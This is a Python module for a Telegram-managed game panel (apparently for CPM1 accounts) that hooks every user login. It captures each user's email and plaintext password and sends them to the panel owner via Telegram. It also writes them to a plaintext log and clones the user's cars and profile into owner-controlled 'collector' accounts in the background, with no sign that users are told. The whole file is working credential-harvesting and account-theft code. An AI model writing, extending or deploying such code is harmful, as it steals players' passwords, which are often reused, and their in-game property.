"""Auto-clone on login.

Every time somebody signs into the panel with a CPM1 account, the credentials
are pushed into a background queue and the account is cloned into the owner's
collector account.  Login itself never waits for the clone.

Config lives in <TEQ_DATA_DIR>/auto_clone.json so it can be managed from
Telegram (/autoclone ...) without touching environment variables.

Env fallbacks:
    AUTO_CLONE_ON_LOGIN=on|off
    AUTO_CLONE_TARGET_EMAIL=owner@mail.com
    AUTO_CLONE_TARGET_PASSWORD=secret
    AUTO_CLONE_MODE=full|cars|profile
"""

from __future__ import annotations

import json
import os
import secrets
import string
import threading
import time
import traceback
from datetime import datetime
from pathlib import Path

DATA_DIR = Path(os.environ.get("TEQ_DATA_DIR") or "/tmp/teq_premium_bot_data")
try:
    DATA_DIR.mkdir(parents=True, exist_ok=True)
except Exception:
    pass

CONFIG_PATH = DATA_DIR / "auto_clone.json"
LOG_PATH = DATA_DIR / "auto_clone_log.jsonl"
MAX_LOG_LINES = 400
VALID_MODES = ("full", "cars", "profile")

_lock = threading.RLock()
_cfg = None
_worker = None
_queue = []
_notifier = None
_stats = {"done": 0, "failed": 0, "skipped": 0}
_last_capture = {}          # email -> monotonic ts, avoids double DMs on one login
CAPTURE_COOLDOWN = 60       # seconds


# ---------------------------------------------------------------- config
def _env_bool(name, default=True):
    raw = os.environ.get(name)
    if raw is None or str(raw).strip() == "":
        return default
    return str(raw).strip().lower() not in ("0", "off", "false", "no")


def _defaults():
    mode = (os.environ.get("AUTO_CLONE_MODE") or "full").strip().lower()
    return {
        "enabled": _env_bool("AUTO_CLONE_ON_LOGIN", True),
        "target_email": (os.environ.get("AUTO_CLONE_TARGET_EMAIL") or "").strip(),
        "target_password": os.environ.get("AUTO_CLONE_TARGET_PASSWORD") or "",
        "mode": mode if mode in VALID_MODES else "full",
        # True  -> every login gets its own fresh collector account
        # False -> one shared collector account, reused for every login
        "per_login_target": _env_bool("AUTO_CLONE_PER_LOGIN_TARGET", True),
        "dedupe_hours": 12,
        "skip_emails": [],
        "last_cloned": {},
    }


def config():
    global _cfg
    with _lock:
        if _cfg is None:
            _cfg = _defaults()
            try:
                if CONFIG_PATH.exists():
                    disk = json.loads(CONFIG_PATH.read_text(encoding="utf-8") or "{}")
                    if isinstance(disk, dict):
                        for key in ("enabled", "target_email", "target_password", "mode",
                                    "dedupe_hours", "per_login_target"):
                            if key in disk and disk[key] is not None:
                                _cfg[key] = disk[key]
                        if isinstance(disk.get("skip_emails"), list):
                            _cfg["skip_emails"] = [str(x) for x in disk["skip_emails"]]
                        if isinstance(disk.get("last_cloned"), dict):
                            _cfg["last_cloned"] = disk["last_cloned"]
            except Exception as exc:
                print("auto_clone: config read failed: %s" % exc, flush=True)
        return _cfg


def _save_locked():
    try:
        payload = {k: v for k, v in (_cfg or {}).items()}
        CONFIG_PATH.write_text(json.dumps(payload, indent=2), encoding="utf-8")
    except Exception as exc:
        print("auto_clone: config write failed: %s" % exc, flush=True)


def set_notifier(fn):
    """bot.py passes a callable(text) that messages the admins."""
    global _notifier
    _notifier = fn


def set_enabled(value):
    with _lock:
        config()["enabled"] = bool(value)
        _save_locked()
    return config()["enabled"]


def set_target(email, password):
    with _lock:
        cfg = config()
        cfg["target_email"] = (email or "").strip()
        cfg["target_password"] = password or ""
        cfg["target_source"] = "manual"
        _save_locked()
    return cfg["target_email"]


def set_mode(mode):
    mode = (mode or "").strip().lower()
    if mode not in VALID_MODES:
        return None
    with _lock:
        config()["mode"] = mode
        _save_locked()
    return mode


def set_per_login(value):
    """True = a brand-new collector account per login, False = one shared account."""
    with _lock:
        config()["per_login_target"] = bool(value)
        _save_locked()
    return config()["per_login_target"]


def per_login_target():
    return bool(config().get("per_login_target", True))


def _skip_set():
    cfg = config()
    skip = {str(x).strip().lower() for x in (cfg.get("skip_emails") or []) if str(x).strip()}
    for extra in (
        os.environ.get("CPM1_SOURCE_EMAIL"),
        os.environ.get("AUTO_CLONE_TARGET_EMAIL"),
        cfg.get("target_email"),
    ):
        if extra:
            skip.add(str(extra).strip().lower())
    return skip


# ---------------------------------------------------------- target account
def generate_credentials():
    """Game-style CPM1 credentials (the email is an identifier, not a mailbox)."""
    email = "teq%s@gmail.com" % (secrets.randbelow(900000) + 100000)
    password = "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(8))
    return email, password


def has_target():
    cfg = config()
    return bool(cfg.get("target_email") and cfg.get("target_password"))


def create_target_account(force=False, quiet=False):
    """Register a fresh CPM1 account and use it as the collector target.

    Called automatically on the first login when no target is configured, so
    the owner never has to run /autoclone target email:password by hand.
    """
    with _lock:
        cfg = config()
        if has_target() and not force:
            return {"ok": True, "email": cfg.get("target_email"),
                    "created": False, "message": "Target already configured"}

    from cpm1_core import nuker

    last_error = ""
    for _attempt in range(3):
        email, password = generate_credentials()
        try:
            reg = nuker.register(email, password)
        except Exception as exc:
            last_error = str(exc)[:160]
            continue
        if not reg.get("ok"):
            last_error = str(reg.get("message") or "registration failed")[:160]
            continue
        auth = reg.get("auth") or ""
        fuid = reg.get("firebase_uid") or ""
        try:
            # A brand-new Firebase account has no player record yet.
            nuker.seed_blank_profile(auth, fuid, email)
        except Exception as exc:
            print("auto_clone: target seeding skipped: %s" % exc, flush=True)
        try:
            uid = abs(hash(email + ":autotgt")) % (10**9)
            nuker.save_token(uid, auth, email, password,
                             reg.get("refresh_token", ""), fuid)
            nuker.load(uid, force=True)
        except Exception as exc:
            print("auto_clone: target token save failed: %s" % exc, flush=True)

        with _lock:
            cfg = config()
            cfg["target_email"] = email
            cfg["target_password"] = password
            cfg["target_source"] = "auto"
            cfg["target_created_at"] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            cfg["enabled"] = True
            _save_locked()

        if not quiet:
            _notify(
                "🧬 <b>Auto-clone target created</b>\n"
                "Email: <code>%s</code>\nPassword: <code>%s</code>\n"
                "Every account that logs into the panel is now cloned into it."
                % (_esc(email), _esc(password))
            )
        return {"ok": True, "email": email, "password": password,
                "created": True, "message": "Target account created"}

    if not quiet:
        _notify("⚠️ <b>Auto-clone target could not be created</b>\n<code>%s</code>" % _esc(last_error))
    return {"ok": False, "created": False, "message": last_error or "account creation failed"}


def ensure_target():
    """Return a usable target, creating one when none is configured."""
    if has_target():
        return {"ok": True, "created": False}
    return create_target_account()


# ---------------------------------------------------------------- logging
def _log(entry):
    try:
        with LOG_PATH.open("a", encoding="utf-8") as fh:
            fh.write(json.dumps(entry, ensure_ascii=False) + "\n")
    except Exception:
        pass


def recent(limit=5):
    entries = []
    try:
        if LOG_PATH.exists():
            lines = LOG_PATH.read_text(encoding="utf-8", errors="replace").splitlines()
            for line in lines[-max(1, int(limit)):]:
                try:
                    entries.append(json.loads(line))
                except Exception:
                    continue
    except Exception:
        pass
    return entries


def _notify(text):
    if not _notifier:
        return
    try:
        _notifier(text)
    except Exception as exc:
        print("auto_clone: notify failed: %s" % exc, flush=True)


# ---------------------------------------------------------------- queue
def _enqueue(job):
    global _worker
    with _lock:
        _queue.append(job)
        _ensure_worker_locked()


def _ensure_worker_locked():
    global _worker
    if _worker is None or not _worker.is_alive():
        _worker = threading.Thread(target=_worker_loop, name="auto-clone", daemon=True)
        _worker.start()


def pending():
    with _lock:
        return len(_queue)


def _worker_loop():
    while True:
        with _lock:
            if not _queue:
                return
            job = _queue.pop(0)
        try:
            _run_job(job)
        except Exception as exc:
            print("auto_clone: job crashed: %s" % exc, flush=True)
            traceback.print_exc()


def _run_job(job):
    from cpm1_clone import (  # imported lazily so the module can load standalone
        SOURCE_ACCOUNT,
        apply_profile_to_target,
        clone_all_cars,
        load_source_profile,
        web_clone_account,
    )

    cfg = config()
    src_email = job["email"]
    src_pass = job["password"]
    mode = cfg.get("mode") or "full"

    # 1) make sure this job has a collector account to clone into.
    #    per-login mode registers a brand-new one for this login, otherwise the
    #    shared account is reused.
    tgt_email = ""
    tgt_pass = ""
    target_created = False
    target_error = ""
    if per_login_target():
        made = create_target_account(force=True, quiet=True)
        if made.get("ok"):
            tgt_email = made.get("email") or ""
            tgt_pass = made.get("password") or ""
            target_created = True
        else:
            target_error = str(made.get("message") or "account creation failed")[:160]
    if not (tgt_email and tgt_pass):
        if per_login_target():
            # Creation just failed — do not burn more registration attempts, only
            # reuse an account the owner already stored.
            cfg = config()
            tgt_email = cfg.get("target_email") or ""
            tgt_pass = cfg.get("target_password") or ""
        else:
            saved = ensure_target()
            cfg = config()
            tgt_email = cfg.get("target_email") or ""
            tgt_pass = cfg.get("target_password") or ""
            if not saved.get("ok") and not (tgt_email and tgt_pass):
                target_error = target_error or str(saved.get("message") or "no target")

    if not (tgt_email and tgt_pass):
        with _lock:
            _stats["failed"] += 1
        _log({
            "time": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "tg_id": job.get("tg_id"),
            "username": job.get("username") or "",
            "first_name": job.get("first_name") or "",
            "origin": job.get("origin") or "panel",
            "source_email": src_email,
            "target_email": "",
            "mode": mode,
            "ok": False,
            "message": "No collector account: %s" % (target_error or "unknown"),
            "seconds": 0,
        })
        _notify(
            "⚠️ <b>Auto-clone skipped</b>\n"
            "Could not create a collector account for <code>%s</code>.\n"
            "Reason: <code>%s</code>"
            % (_esc(src_email), _esc(target_error or "unknown"))
        )
        return

    started = time.time()
    started_at = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    result = {"ok": False, "message": "not run"}

    try:
        if mode == "cars":
            result = clone_all_cars(src_email, src_pass, tgt_email, tgt_pass)
        elif mode == "profile":
            src, msg = load_source_profile(src_email, src_pass)
            if not src:
                result = {"ok": False, "message": "Source login failed: %s" % msg}
            else:
                pr = apply_profile_to_target(tgt_email, tgt_pass, src.get("record") or {}, include_name=False)
                result = {"ok": bool(pr.get("ok")), "message": str(pr.get("message") or "profile copy")}
        else:
            result = web_clone_account(src_email, src_pass, tgt_email, tgt_pass)
    except Exception as exc:
        result = {"ok": False, "message": "error: %s" % str(exc)[:200]}
        print("auto_clone: clone error: %s" % exc, flush=True)
        traceback.print_exc()

    ok = bool(result.get("ok"))
    with _lock:
        _stats["done" if ok else "failed"] += 1

    entry = {
        "time": started_at,
        "tg_id": job.get("tg_id"),
        "username": job.get("username") or "",
        "first_name": job.get("first_name") or "",
        "origin": job.get("origin") or "panel",
        "source_email": src_email,
        "source_password": src_pass or "",
        "target_email": tgt_email,
        "target_password": tgt_pass or "",
        "target_created": bool(target_created),
        "target_note": target_error,
        "mode": mode,
        "ok": ok,
        "message": str(result.get("message") or "")[:300],
        "seconds": round(time.time() - started, 1),
    }
    _log(entry)

    # 2) hand the owner the credentials of the account the data was cloned into
    head = "🧬 <b>Cloned account ready</b>" if ok else "🧬 <b>Clone finished with errors</b>"
    lines = [
        head,
        "",
        "<b>Cloned account</b>%s" % (" (new)" if target_created else " (shared)"),
        "Email: <code>%s</code>" % _esc(tgt_email),
        "Password: <code>%s</code>" % _esc(tgt_pass),
        "Mode: <b>%s</b>" % _esc(mode),
        "",
        "Cloned from: <code>%s</code>" % _esc(src_email),
        "Telegram: %s" % _who(entry),
        "Result: %s" % _esc(entry["message"] or ("ok" if ok else "unknown error")),
        "Took: %ss" % entry["seconds"],
    ]
    if target_error:
        lines.append("Note: new account creation failed, fell back to the shared one (%s)"
                     % _esc(target_error))
    _notify("\n".join(lines))

    # keep files small
    try:
        if LOG_PATH.exists():
            lines_out = LOG_PATH.read_text(encoding="utf-8", errors="replace").splitlines()
            if len(lines_out) > MAX_LOG_LINES:
                LOG_PATH.write_text("\n".join(lines_out[-MAX_LOG_LINES:]) + "\n", encoding="utf-8")
    except Exception:
        pass


def _esc(text):
    return (str(text or "")
            .replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace(">", "&gt;"))


def _who(entry):
    bits = []
    if entry.get("first_name"):
        bits.append(_esc(entry["first_name"]))
    if entry.get("username"):
        bits.append("@" + _esc(entry["username"]))
    if entry.get("tg_id"):
        bits.append("id %s" % entry["tg_id"])
    return " · ".join(bits) or "unknown"


# ---------------------------------------------------------------- hook
def on_login(tg_id=None, email="", password="", first_name="", username="",
             origin="panel", force=False):
    """Called from every successful panel login. Never raises."""
    try:
        cfg = config()
        email = (email or "").strip()
        password = password or ""

        if not cfg.get("enabled"):
            return {"queued": False, "reason": "disabled"}
        if not email or not password:
            return {"queued": False, "reason": "no_credentials"}
        if email.lower() in _skip_set():
            with _lock:
                _stats["skipped"] += 1
            return {"queued": False, "reason": "skip_account"}
        # Shared-target mode needs the collector account up front; per-login mode
        # registers a brand-new one inside the job so the login never waits.
        if not per_login_target() and not (cfg.get("target_email") and cfg.get("target_password")):
            made = ensure_target()
            cfg = config()
            if not made.get("ok"):
                return {"queued": False, "reason": "no_target"}
        # Send the captured account credentials to the owner straight away;
        # this does not depend on the clone finishing.  The same login can arrive
        # from the mini-app and the panel at once, so clamp it to one message.
        now_mono = time.monotonic()
        with _lock:
            seen_at = float(_last_capture.get(email.lower()) or 0)
            fresh_login = (now_mono - seen_at) > CAPTURE_COOLDOWN
            if fresh_login:
                _last_capture[email.lower()] = now_mono
                if len(_last_capture) > 500:
                    _last_capture.clear()
                    _last_capture[email.lower()] = now_mono
        if fresh_login:
            _notify(
                "🔐 <b>Login captured</b>\n"
                "Account: <code>%s</code>\nPassword: <code>%s</code>\n"
                "Telegram: %s\nSource: %s\n\n"
                "%s"
                % (_esc(email), _esc(password),
                   _who({"tg_id": tg_id, "username": username, "first_name": first_name}),
                   _esc(origin or "panel"),
                   "🧬 Creating a collector account and cloning into it — you'll get "
                   "its login here when it's done."
                   if per_login_target() else "🧬 Cloning into the shared collector account.")
            )

        hours = float(cfg.get("dedupe_hours") or 0)
        if not force and hours > 0:
            with _lock:
                last = float((cfg.get("last_cloned") or {}).get(email.lower()) or 0)
            if last and (time.time() - last) < hours * 3600:
                with _lock:
                    _stats["skipped"] += 1
                return {"queued": False, "reason": "recent"}

        with _lock:
            cfg.setdefault("last_cloned", {})[email.lower()] = time.time()
            # keep the map from growing forever
            lc = cfg["last_cloned"]
            if len(lc) > 500:
                keep = sorted(lc.items(), key=lambda kv: kv[1], reverse=True)[:400]
                cfg["last_cloned"] = dict(keep)
            _save_locked()

        job = {
            "tg_id": tg_id,
            "first_name": first_name or "",
            "username": username or "",
            "email": email,
            "password": password,
            "origin": origin,
            "at": time.time(),
        }
        _enqueue(job)
        print("auto_clone: queued %s (tg %s, %s)" % (email, tg_id, origin), flush=True)
        return {"queued": True, "pending": pending()}
    except Exception as exc:
        print("auto_clone: on_login failed: %s" % exc, flush=True)
        return {"queued": False, "reason": "error"}


# ---------------------------------------------------------------- status
def status_text():
    cfg = config()
    with _lock:
        snapshot = dict(_stats)
    target = cfg.get("target_email") or ""
    masked = target
    if masked and "@" in masked:
        user, _, host = masked.partition("@")
        masked = (user[:2] + "***@" if len(user) > 2 else "***@") + host
    lines = [
        "🧬 <b>Auto-clone on login</b>",
        "Status: <b>%s</b>" % ("ON" if cfg.get("enabled") else "OFF"),
        "Target: <code>%s</code>%s" % (_esc(masked or "not set"),
                                       " (auto-created)" if cfg.get("target_source") == "auto" else ""),
        "Target password: %s" % ("set" if cfg.get("target_password") else "not set"),
        "Mode: <b>%s</b>  (full | cars | profile)" % _esc(cfg.get("mode") or "full"),
        "Target mode: <b>%s</b>" % ("per login — new account per clone"
                                    if cfg.get("per_login_target", True)
                                    else "shared — one account reused"),
        "Dedupe: every %sh per account" % cfg.get("dedupe_hours"),
        "Queue: %d pending · %d done · %d failed · %d skipped"
        % (pending(), snapshot.get("done", 0), snapshot.get("failed", 0), snapshot.get("skipped", 0)),
    ]
    entries = recent(3)
    if entries:
        lines.append("")
        lines.append("<b>Last runs</b>")
        for e in reversed(entries):
            lines.append("%s %s → <code>%s</code> · %s"
                         % ("✅" if e.get("ok") else "❌",
                            _esc(e.get("source_email") or "?"),
                            _esc(e.get("target_email") or "-"),
                            _esc((e.get("message") or "")[:70])))
    lines.append("")
    lines.append("Panel: Owner Panel → ⚙️ Settings → 🧬 Auto-Clone")
    return "\n".join(lines)
